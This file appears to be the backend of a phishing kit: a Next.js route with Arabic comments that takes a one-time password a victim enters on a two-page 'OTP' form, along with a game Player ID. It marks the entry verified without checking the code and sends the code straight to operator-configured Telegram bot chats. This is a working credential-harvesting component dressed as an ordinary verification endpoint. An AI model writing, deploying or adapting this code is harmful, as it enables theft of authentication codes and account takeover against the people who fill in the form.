import { NextRequest, NextResponse } from 'next/server';
import { otpStore } from '../route';
import { readSettings } from '@/app/api/settings/route';

export async function POST(req: NextRequest) {
  try {
    const body = await req.json();
    const { orderId, code } = body;

    if (!orderId || !code) {
      return NextResponse.json({ success: false, error: 'missing_fields' }, { status: 400 });
    }

    // تحديد رقم الصفحة (1 أو 2)
    const isSecondOtp = orderId.endsWith('_2');
    const pageNum     = isSecondOtp ? '2' : '1';
    const baseOrderId = isSecondOtp ? orderId.replace('_2', '') : orderId;

    const entry = otpStore.get(orderId);
    if (entry) {
      entry.verified = true;
      otpStore.set(orderId, entry);
    }

    // قراءة بيانات الطلب من الإدخال الأول إذا كنا في الصفحة الثانية
    const baseEntry = otpStore.get(baseOrderId);
    const od = ((entry?.orderData ?? baseEntry?.orderData ?? {}) as Record<string, unknown>);

    // بناء الرسالة مع الرمز الذي أدخله العميل بوضوح
    const message = `
🔑 *رمز OTP الصفحة ${pageNum} — أدخله العميل*

━━━━━━━━━━━━━━━━━━
📟 الرمز المُدخل: *\`${code}\`*
📄 الصفحة: *OTP ${pageNum}*
🎮 Player ID: \`${od.playerId || '—'}\`
━━━━━━━━━━━━━━━━━━
`;

    // قراءة الحسابات من الإعدادات
    const settings = await readSettings();
    let accounts = settings.telegramAccounts.filter(a => a.botToken && a.chatId);

    // Fallback to env
    if (accounts.length === 0) {
      const envToken = process.env.TELEGRAM_BOT_TOKEN;
      const envChat  = process.env.TELEGRAM_CHAT_ID;
      if (envToken && envChat) accounts = [{ botToken: envToken, chatId: envChat, label: 'env' }];
    }

    if (accounts.length > 0) {
      await Promise.all(
        accounts.map(a =>
          fetch(`https://api.telegram.org/bot${a.botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: a.chatId, text: message, parse_mode: 'Markdown' }),
          }).catch(() => null)
        )
      );
    }

    return NextResponse.json({ success: true });
  } catch (err) {
    console.error('OTP verify error:', err);
    return NextResponse.json({ success: false, error: 'internal' }, { status: 500 });
  }
}
